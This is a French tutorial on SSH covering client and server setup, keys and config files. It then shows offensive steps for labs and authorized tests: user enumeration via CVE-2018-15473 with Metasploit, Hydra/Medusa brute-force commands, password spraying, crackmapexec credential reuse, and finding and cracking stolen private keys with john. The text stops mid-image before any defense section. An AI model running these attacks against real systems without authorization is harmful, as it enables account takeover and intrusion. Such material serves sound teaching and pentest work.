---
title: "SSH : commandes, clés, attaques et défenses du port 22"
description: "SSH expliqué simplement : se connecter, créer clés et tunnels, puis énumération, brute force et vol de clés sur le port 22, et les défenses à mettre en place."
image: /ssh.webp
draft: false
date: 2027-01-01
categories:
  - networking
subcategories:
  - porte
tags:
  - openssh
  - ssh-tunneling
featured: true
slug: ssh
keyword: ssh
ai_label: translated
---
**SSH est le protocole qui vous permet de commander un ordinateur à distance grâce à une connexion chiffrée, généralement sur le port TCP 22.** Vous trouverez ici les commandes pour l'utiliser sous Linux, macOS et Windows, puis les techniques pour l'attaquer en laboratoire, dans les CTF et lors des tests autorisés, ainsi que les configurations qui les bloquent.

## Qu'est-ce que SSH et comment ça marche

SSH signifie **Secure Shell**, « shell sécurisé ». Il vous donne le terminal d'une autre machine comme si vous étiez assis devant. Il a remplacé Telnet, qui envoie tout en clair, mot de passe compris. Aujourd'hui, il sert aussi à copier des fichiers, à publier du code sur GitHub et à faire passer d'autres services dans un canal chiffré.

De l'autre côté, un programme écoute, `sshd`, généralement sur le port TCP 22. À chaque connexion, les mêmes étapes se succèdent, dans cet ordre :

![La connexion SSH : d'abord le canal chiffré, puis la preuve de votre identité](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDU4NSIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtWb3RyZSBQQyB8IFNlcnZldXIgU1NIJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IE91dnJlIGxhIGNvbm5leGlvbiBzdXIgbGUgcG9ydCAyMiZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBBbm5vbmNlIHNhIHZlcnNpb24sIGVuIGNsYWlyJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IE1vbnRyZSBzYSBjbMOpIHB1YmxpcXVlJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IFNlIG1ldCBkJiN4Mjc7YWNjb3JkIHN1ciBsZXMgY2zDqXMgZXQgY2hpZmZyZSBsZSBjYW5hbCZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBWw6lyaWZpZSBxdWkgdm91cyDDqnRlcyBwYXIgbW90IGRlIHBhc3NlIG91IHBhciBjbMOpJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IE91dnJlIGxlIHRlcm1pbmFsJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjU4NSIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjU3MyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjU3MyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjEwMi4zNjQiIHk9Ijg5IiB3aWR0aD0iMzU1LjI3MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gT3V2cmUgbGEgY29ubmV4aW9uIHN1ciBsZSBwb3J0IDIyPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxMzgiIHgyPSI0MTAiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjEyNC4zMiIgeT0iMTYyIiB3aWR0aD0iMzExLjM1OSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gQW5ub25jZSBzYSB2ZXJzaW9uLCBlbiBjbGFpcjwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMjExIiB4Mj0iMTUwIiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNTIuODI1IiB5PSIyMzUiIHdpZHRoPSIyNTQuMzUiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIE1vbnRyZSBzYSBjbMOpIHB1YmxpcXVlPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIyODQiIHgyPSIxNTAiIHkyPSIyODQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjY4LjQ2NjQiIHk9IjMwOCIgd2lkdGg9IjQyMy4wNjciIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIFNlIG1ldCBkJ2FjY29yZCBzdXIgbGVzIGNsw6lzIGV0IGNoaWZmcmUgbGU8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSIzNTMiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPmNhbmFsPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIzODAiIHgyPSI0MTAiIHkyPSIzODAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjY2LjM0NzgiIHk9IjQwNCIgd2lkdGg9IjQyNy4zMDQiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI0MjYiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjUuIFbDqXJpZmllIHF1aSB2b3VzIMOqdGVzIHBhciBtb3QgZGUgcGFzc2Ugb3U8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI0NDkiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPnBhciBjbMOpPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSI0NzYiIHgyPSI0MTAiIHkyPSI0NzYiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE3NS43NDUiIHk9IjUwMCIgd2lkdGg9IjIwOC41MTEiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI1MjIiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjYuIE91dnJlIGxlIHRlcm1pbmFsPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSI1NDkiIHgyPSIxNTAiIHkyPSI1NDkiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTQ2IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5Wb3RyZSBQQzwvdGV4dD4KICA8cmVjdCB4PSIyODgiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0MTQiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlNlcnZldXIgU1NIPC90ZXh0Pgo8L3N2Zz4K)

Deux étapes intéressent l'attaquant. La version circule avant le chiffrement, donc n'importe qui peut la lire. Et le chiffrement n'aide pas si le mot de passe est faible ou si la clé est tombée entre de mauvaises mains : presque toutes les attaques ci-dessous passent par là.

### Différence entre SSH, Telnet, SFTP, TLS et VPN

SSH n'est ni un VPN ni SSL : ces noms reviennent souvent ensemble, mais ils ne font pas le même travail.

| Nom | À quoi ça sert | Différence avec SSH |
| --- | --- | --- |
| Telnet | Terminal à distance, port 23 | Tout passe en clair. Si vous le trouvez actif, désactivez-le |
| SFTP | Copier des fichiers | Passe à l'intérieur de SSH : même port et mêmes identifiants |
| TLS (l'ancien SSL) et HTTPS | Chiffrer sites et applications, en général sur le port 443 | Protège le trafic d'un programme, ne donne pas de terminal |
| VPN | Relier votre appareil à tout un réseau | SSH vous amène sur une seule machine, ou sur un port grâce à un tunnel |
| RDP | Bureau à distance de Windows, port 3389 | Affiche l'écran, SSH seulement le texte |

## Se connecter en SSH depuis Linux, macOS et Windows

Pour établir une connexion SSH, la commande est la même partout. Ouvrez le terminal (sous Windows, l'invite de commandes ou PowerShell convient) et tapez utilisateur, arobase, adresse :

```bash
ssh user@server

# Serveur sur un autre port
ssh -p 2222 user@server

# Exécute une seule commande puis quitte
ssh user@server id
```

La première fois, le client indique qu'il ne connaît pas le serveur et affiche son empreinte (un code qui identifie la clé de la machine). Comparez-la avec celle que vous donne la personne qui gère le serveur, puis tapez `yes`. Si un jour `REMOTE HOST IDENTIFICATION HAS CHANGED` apparaît, la clé a changé : soit le serveur a été réinstallé, soit quelqu'un s'est glissé entre vous. Vérifiez avant de supprimer l'ancienne avec `ssh-keygen -R <host>`.

### Activer le serveur SSH sous Ubuntu

Pour entrer dans une machine Ubuntu, le serveur doit tourner sur cette machine :

```bash
sudo apt install openssh-server

# Vérifie la configuration avant chaque redémarrage
sudo sshd -t
sudo systemctl restart ssh.service
```

`sshd -t` vérifie la configuration : si rien ne s'affiche, elle est correcte. Faites-le toujours avant de redémarrer, car avec une erreur le serveur peut ne pas repartir et, si SSH est votre seul accès, vous vous retrouvez à la porte. La configuration se trouve dans `/etc/ssh/sshd_config` et dans les fichiers présents dans `/etc/ssh/sshd_config.d/`.

### Activer le serveur SSH sous Windows

Windows intègre déjà le client et le serveur OpenSSH. Sous Windows Server 2025, le serveur est installé et il suffit de le démarrer ; sur les autres versions, ajoutez d'abord la fonctionnalité **OpenSSH Server**. Depuis PowerShell en administrateur :

```powershell
Start-Service sshd
Set-Service -Name sshd -StartupType 'Automatic'
```

La deuxième ligne le relance à chaque démarrage. Pour administrer Windows sans SSH, il existe aussi WinRM sur le port 5985.

### SSH sur Raspberry Pi

Sur Raspberry Pi OS, le serveur SSH doit être activé. Le moment le plus pratique est avant le premier démarrage : dans **Raspberry Pi Imager**, activez SSH dans la partie dédiée à l'accès à distance, avec le nom d'utilisateur et le mot de passe. Si le système tourne déjà, utilisez `sudo raspi-config` et cherchez SSH parmi les interfaces, ou créez un fichier vide et redémarrez :

```bash
sudo touch /boot/firmware/ssh
sudo reboot
```

Depuis un autre ordinateur du même réseau :

```bash
ssh <USER>@raspberrypi.local
```

Si ce nom ne répond pas, utilisez l'adresse IP affichée par le routeur. Ne gardez jamais le couple par défaut `pi` et `raspberry` : c'est le premier que testent les bots, et aussi le premier à vérifier lors d'un test.

### SSH sur Mac, iPhone et iPad

Sur Mac, le client est déjà présent : ouvrez **Terminal** et tapez `ssh user@server`. Pour entrer *dans* le Mac, il faut activer le serveur : **Réglages Système**, **Général**, **Partage**, puis **Connexion à distance**. Dans la même fenêtre, choisissez quels utilisateurs peuvent entrer et lisez la commande déjà prête. Ne laissez que ceux qui en ont besoin.

Sur iPhone et iPad, il faut une application avec un client SSH. Choisissez-en une qui enregistre les clés sur l'appareil et les protège avec le code ou la reconnaissance faciale, car on y trouve les accès à vos serveurs.

## Clés SSH : les créer avec ssh-keygen et les utiliser

Une clé SSH est une paire de fichiers. La **privée** reste sur votre ordinateur, la **publique** (celle qui finit dans `.pub`) se copie sur le serveur. En règle générale, celui qui possède la clé privée entre sans connaître le mot de passe du compte.

```bash
# Crée la paire
ssh-keygen -t ed25519

# Copie la clé publique sur le serveur
ssh-copy-id user@server
```

Choisissez `ed25519` : elle est courte et rapide. RSA 4096 bits ne sert qu'avec les vieux systèmes qui ne la connaissent pas. Quand `ssh-keygen` demande la passphrase (un mot de passe qui protège le fichier), saisissez-la : si l'on vous vole le fichier, le voleur doit encore la deviner. `ssh-copy-id` ajoute la clé publique au fichier `~/.ssh/authorized_keys` du serveur, la liste des clés autorisées à entrer.

Pour GitHub, la paire est la même : collez le contenu de `id_ed25519.pub` dans les paramètres de votre compte, puis testez :

```bash
ssh -T git@github.com
```

Si la réponse vous salue avec votre nom d'utilisateur, ça marche. Elle indique aussi qu'aucun shell n'est proposé, et c'est normal.

### Clés SSH sous Windows : ssh-keygen, PuTTY et PuTTYgen

Sous Windows, la voie directe passe par PowerShell : `ssh-keygen` est déjà là. Il manque seulement `ssh-copy-id`, donc la clé publique se copie ainsi :

```powershell
ssh-keygen -t ed25519
type $env:USERPROFILE\.ssh\id_ed25519.pub | ssh user@server "cat >> .ssh/authorized_keys"
```

Si le serveur est un autre Windows et que l'utilisateur est administrateur, la clé doit aller dans `C:\ProgramData\ssh\administrators_authorized_keys`. C'est une raison fréquente de « la clé est bonne mais ça ne passe pas ».

**PuTTY** est le client graphique. **PuTTYgen** est le programme qui crée ses clés, dans un format à lui, avec l'extension `.ppk`. OpenSSH ne le lit pas, donc il faut parfois convertir. Dans PuTTYgen, chargez le fichier et exportez-le au format OpenSSH depuis le menu **Conversions**. Sous Linux, une commande suffit :

```bash
# De PuTTY à OpenSSH
puttygen key.ppk -O private-openssh -o id_key

# D'OpenSSH à PuTTY
puttygen id_key -o key.ppk
```

Cela sert aussi en test : un fichier `.ppk` trouvé dans un dossier partagé est une clé privée comme les autres.

### Le fichier ssh config pour ne pas tout retaper

Avec plusieurs serveurs, le fichier `~/.ssh/config` est pratique. Avec ces lignes, il suffit d'écrire `ssh web` :

```text
Host web
    HostName 10.10.10.10
    User admin
    Port 2222
    IdentityFile ~/.ssh/id_ed25519
```

Lors d'un test autorisé, c'est l'un des premiers fichiers à lire sur une machine compromise : il indique où l'utilisateur peut aller et avec quelle clé.

### Clé SSH pour GitHub et GitLab

Avec une clé SSH, vous téléchargez et envoyez du code sans taper le mot de passe à chaque fois. Créez la paire, faites-la mémoriser par l'agent (le programme qui garde en mémoire les clés ouvertes) et affichez la partie publique :

```bash
ssh-keygen -t ed25519 -C "you@example.com"

eval "$(ssh-agent -s)"
ssh-add ~/.ssh/id_ed25519

cat ~/.ssh/id_ed25519.pub
```

Copiez toute la ligne et collez-la dans votre compte :

- **GitHub** : photo de profil, **Settings**, **SSH and GPG keys**, **New SSH key**.
- **GitLab** : avatar, **Edit profile**, **Access**, **SSH keys**, **Add new key**.

Testez ensuite la connexion :

```bash
ssh -T git@github.com
ssh -T git@gitlab.com
```

Si le réseau où vous vous trouvez bloque le port 22, GitHub répond aussi sur le 443. Ajoutez ces lignes à `~/.ssh/config` :

```text
Host github.com
    Hostname ssh.github.com
    Port 443
    User git
```

Lors d'un test d'intrusion, c'est l'inverse qui compte : une clé trouvée sur un serveur peut ouvrir les dépôts de l'entreprise. `ssh -T` avec cette clé vous indique à quel compte elle appartient, avant même de télécharger quoi que ce soit.

## Énumération : ce que révèle le port 22

L'énumération (rassembler des informations avant d'attaquer) commence par la bannière, la ligne avec laquelle le serveur se présente. Les essais sur `127.0.0.1` présentés sur cette page viennent de notre serveur de laboratoire, OpenSSH 9.6p1 sous Ubuntu, à l'écoute sur le port 2222.

```bash
nc -vn 127.0.0.1 2222
```

```text
SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20
```

Vous y lisez le programme, la version et le système. Faites attention à la partie finale : Ubuntu et Debian corrigent les failles sans changer le numéro d'OpenSSH. Un « 9.6p1 » peut donc être déjà à jour ; comparez la version complète du paquet avec les avis de la distribution avant d'écrire « vulnérable » dans un rapport.

Ensuite, demandez au serveur ce qu'il accepte. Les mêmes contrôles se font avec [Nmap](/fr/articles/nmap/) et avec ssh-audit :

```bash
# Version et clés du serveur
nmap -sV -sC -p 22 <IP>

# SSH est-il caché sur un autre port ?
nmap -p- --open <IP>

# Méthodes d'accès pour un utilisateur
nmap -p 22 --script ssh-auth-methods --script-args="ssh.user=root" <IP>

# Algorithmes : d'abord la liste simple, puis celle avec jugement
nmap -p 22 --script ssh2-enum-algos <IP>
ssh-audit <IP>

# Clé publique du serveur
ssh-keyscan -t ed25519 <IP>
```

La réponse qui décide de la suite est celle de `ssh-auth-methods` :

```text
| ssh-auth-methods:
|   Supported authentication methods:
|     publickey
|     password
|_    keyboard-interactive
```

- **Si `password` apparaît** : il vaut la peine de tester des identifiants.
- **Si seul `publickey` apparaît** : le brute force ne sert à rien, il faut trouver une clé.
- **Si `keyboard-interactive` apparaît** : ça peut être un simple mot de passe ou un second facteur, on le voit en essayant d'entrer.

Si `ssh-keyscan` renvoie la même clé sur deux adresses, vous regardez la même machine ou deux copies du même disque. Les anciens algorithmes signalés par `ssh-audit` vont dans le rapport, mais à eux seuls ils ne font entrer personne.

### Repérer les utilisateurs valides (CVE-2018-15473)

Jusqu'à la version 7.7 incluse, OpenSSH répond différemment à une requête mal formée selon que l'utilisateur existe ou non. Avec une liste de noms, on obtient les vrais, sans connaître aucun mot de passe. Metasploit propose un module prêt à l'emploi :

```text
msfconsole -q
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS 10.10.10.10
set USER_FILE /usr/share/metasploit-framework/data/wordlists/unix_users.txt
run
```

Ajoutez d'abord un nom inventé à la liste : si le module dit que celui-là existe aussi, le résultat ne vaut rien. Sur les versions corrigées, les noms se cherchent ailleurs : site, e-mails, métadonnées des documents.

## Identifiants par défaut et brute force des mots de passe

Il faut un serveur qui accepte `password`. Avant le brute force (tester les mots de passe un par un), essayez ceux d'usine : quelques tentatives suffisent et ne laissent pas une traînée d'erreurs.

| Système | Utilisateur | Mot de passe |
| --- | --- | --- |
| Raspberry Pi (anciennes images) | `pi` | `raspberry` |
| Cisco | `cisco` | `cisco` |
| Machines de test Linux | `root` | `root`, `toor` |

Si cela ne marche pas, passez à une liste. Hydra est le choix courant, Medusa fait le même travail :

```bash
# Un utilisateur, beaucoup de mots de passe
hydra -l admin -P passwords.txt -t 4 ssh://<IP>

# La même chose avec Medusa
medusa -h <IP> -u admin -P passwords.txt -M ssh -t 4

# Alternatives
ncrack -p 22 --user root -P passwords.txt <IP>
legba ssh --username admin --password passwords.txt --target <IP>:22
```

Dans le laboratoire, avec une liste de trois mots de passe, Hydra répond ainsi :

```text
[2222][ssh] host: 127.0.0.1   login: lab   password: sunshine
1 of 1 target successfully completed, 1 valid password found
```

Restez sur `-t 4` : avec trop de tentatives à la fois, beaucoup de serveurs coupent les connexions et vous perdez des mots de passe valides sans vous en rendre compte. Avec un seul mot de passe et beaucoup d'utilisateurs (`-L users.txt -p`), on parle de password spraying, qui ne bloque pas les comptes individuels.

Les versions récentes d'OpenSSH ont aussi un frein automatique, **PerSourcePenalties** : elles refusent pendant un moment l'adresse qui se trompe trop souvent, sans rien configurer. La 9.6 de notre laboratoire ne l'a pas encore. Si le serveur cesse soudain de répondre uniquement à vous, la raison est souvent celle-là, ou fail2ban.

### Le même mot de passe sur d'autres machines

Un identifiant trouvé doit être testé sur le reste du réseau inclus dans le périmètre : les administrateurs réutilisent souvent le même.

```bash
crackmapexec ssh <SUBNET> -u admin -p <PASSWORD> --continue-on-success
```

Le marqueur `[+]` indique où cela fonctionne. CrackMapExec n'est plus développé : son successeur est NetExec, et la commande commence par `netexec`. Les anciennes machines Unix peuvent se faire confiance mutuellement même sans mot de passe, avec rlogin sur le port 513.

## Clés privées volées : les trouver, les ouvrir, les utiliser

Quand le serveur n'accepte que les clés, il faut en trouver une. On les repère dans les dossiers personnels, les sauvegardes, les dépôts Git et les partages ouverts, par exemple un FTP à accès anonyme. Si vous avez déjà un shell sur la machine :

```bash
find / -name authorized_keys 2>/dev/null
find / -name "id_*" 2>/dev/null

# Fichiers de n'importe quel nom qui contiennent une clé privée
grep -lr "PRIVATE KEY" /home /root /opt /var 2>/dev/null
```

SSH-KeyHunter automatise cette recherche. Une fois la clé en main, vérifiez si elle est protégée, puis utilisez-la :

```bash
chmod 600 id_rsa

# Affiche la clé publique seulement s'il n'y a pas de passphrase
ssh-keygen -y -P '' -f id_rsa

ssh -i id_rsa user@server
```

`ssh-keygen -y` affiche la clé publique quand la privée n'est pas protégée ; sinon il répond `incorrect passphrase supplied`. À la fin de la clé publique, il y a souvent un commentaire avec un nom et une machine : c'est un bon indice pour le nom d'utilisateur à tester. Sans `chmod 600`, le client ignore la clé parce que d'autres utilisateurs pourraient la lire :

```text
Permissions 0644 for 'id_lab' are too open.
This private key will be ignored.
```

S'il y a une passphrase, on essaie de la deviner sur votre ordinateur, sans toucher au serveur :

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
```

`ssh2john` transforme la clé en hash (une empreinte à partir de laquelle on peut seulement tenter de remonter au mot de passe) et John la compare avec la liste. Avec une passphrase longue et aléatoire, vous n'arrivez pas au bout, et aucun journal du serveur n'a gardé trace de vous.

### De la clé à root : une chaîne complète

Dans un CTF, le port 22 est presque toujours la deuxième étape, pas la première :

![Une chaîne typique de CTF : la clé se trouve ailleurs, SSH ouvre la porte, sudo mène à root](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDYyMyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90OyEgRlRQIGFub255bWUgfCBMZXMgc2F1dmVnYXJkZXMgY29udGllbm5lbnQgdW5lIGNsw6kgcHJpdsOpZSZxdW90OywgJnF1b3Q7ISBQYXNzcGhyYXNlIHwgSm9obiBsYSB0cm91dmUgYXZlYyB1bmUgbGlzdGUgZGUgbW90cyZxdW90OywgJnF1b3Q7ISBBY2PDqHMgU1NIIHwgTGEgY2zDqSBvdXZyZSBsYSBzZXNzaW9uIGQmI3gyNzt1biB1dGlsaXNhdGV1ciBvcmRpbmFpcmUmcXVvdDssICZxdW90OyEgc3VkbyBtYWwgY29uZmlndXLDqSB8IFVuIHByb2dyYW1tZSBpbm9mZmVuc2lmIHRvdXJuZSBlbiByb290JnF1b3Q7LCAmcXVvdDshIFJvb3QgfCBDZSBwcm9ncmFtbWUgb3V2cmUgdW4gc2hlbGwmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNjIzIiBmaWxsPSIjNmIwMDAxIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI0IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjYyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiBGVFAgYW5vbnltZTwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9Ijg4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5MZXMgc2F1dmVnYXJkZXMgY29udGllbm5lbnQgdW5lIGNsw6kgcHJpdsOpZTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMTA3IiB4Mj0iMjgwIiB5Mj0iMTQ1IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyNCIgeT0iMTQ3IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+Mi4gUGFzc3BocmFzZTwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjIxMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+Sm9obiBsYSB0cm91dmUgYXZlYyB1bmUgbGlzdGUgZGUgbW90czwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjMwIiB4Mj0iMjgwIiB5Mj0iMjY4IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyNCIgeT0iMjcwIiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMwOCIgdGV4dC1hbmNob3I9Im1